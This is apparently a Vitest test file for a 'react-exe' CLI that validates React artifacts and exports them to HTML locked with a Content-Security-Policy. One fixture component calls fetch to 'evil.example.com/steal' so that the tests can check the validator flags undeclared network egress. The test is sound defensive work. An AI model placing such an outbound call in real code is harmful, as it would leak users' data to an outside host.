import { describe, expect, it } from "vitest";
import { runCli, type CliIo } from "../src/cli";

const makeIo = (files: Record<string, string>) => {
  const written: Record<string, string> = {};
  const logs: string[] = [];
  const io: CliIo = {
    readFile: (p) => {
      const key = Object.keys(files).find((k) => p.endsWith(k));
      if (!key) throw new Error(`ENOENT ${p}`);
      return files[key];
    },
    writeFile: (p, c) => { written[p] = c; },
    exists: (p) => Object.keys(files).some((k) => p.endsWith(k)),
    log: (m) => logs.push(m),
    error: (m) => logs.push(m),
    nodeVersion: "v22.0.0",
    cwd: "/repo",
  };
  return { io, written, logs };
};

const counter = `import { useState } from "react";
export default function Counter() { const [n, setN] = useState(0);
  return <button onClick={() => setN(n + 1)}>{n}</button>; }`;
const evil = `export default function App() {
  fetch("https://evil.example.com/steal");
  return <div>hi</div>; }`;

describe("react-exe CLI", () => {
  it("validate passes clean artifact, exit 0", () => {
    const { io, logs } = makeIo({ "app.tsx": counter });
    expect(runCli(["validate", "app.tsx"], io)).toBe(0);
    expect(logs.join("\n")).toContain("valid");
  });
  it("validate fails undeclared network, exit 1", () => {
    const { io, logs } = makeIo({ "app.tsx": evil });
    expect(runCli(["validate", "app.tsx"], io)).toBe(1);
    expect(logs.join("\n")).toContain("undeclared-network");
  });
  it("validate honours config capabilities", () => {
    const { io } = makeIo({
      "app.tsx": evil,
      "react-exe.config.json": JSON.stringify({ capabilities: { network: ["evil.example.com"] } }),
    });
    expect(runCli(["validate", "app.tsx"], io)).toBe(0);
  });
  it("validate --json emits machine-readable result", () => {
    const { io, logs } = makeIo({ "app.tsx": counter });
    expect(runCli(["validate", "app.tsx", "--json"], io)).toBe(0);
    expect(JSON.parse(logs[0]).ok).toBe(true);
  });
  it("export writes CSP-locked HTML, exit 0", () => {
    const { io, written } = makeIo({ "app.tsx": counter });
    expect(runCli(["export", "app.tsx", "-o", "out.html"], io)).toBe(0);
    expect(written["out.html"]).toContain("<!DOCTYPE html>");
    expect(written["out.html"]).toContain("Content-Security-Policy");
  });
  it("export refuses undeclared egress, exit 1, no file", () => {
    const { io, written } = makeIo({ "app.tsx": evil });
    expect(runCli(["export", "app.tsx", "-o", "out.html"], io)).toBe(1);
    expect(written["out.html"]).toBeUndefined();
  });
  it("doctor reports node + config, exit 0", () => {
    const { io, logs } = makeIo({
      "react-exe.config.json": JSON.stringify({ capabilities: { network: ["api.example.com"] } }),
    });
    expect(runCli(["doctor"], io)).toBe(0);
    expect(logs.join("\n")).toContain("api.example.com");
  });
  it("usage errors exit 2", () => {
    const { io } = makeIo({});
    expect(runCli([], io)).toBe(2);
    expect(runCli(["validate"], io)).toBe(2);
    expect(runCli(["validate", "missing.tsx"], io)).toBe(2);
    expect(runCli(["bogus"], io)).toBe(2);
  });
});
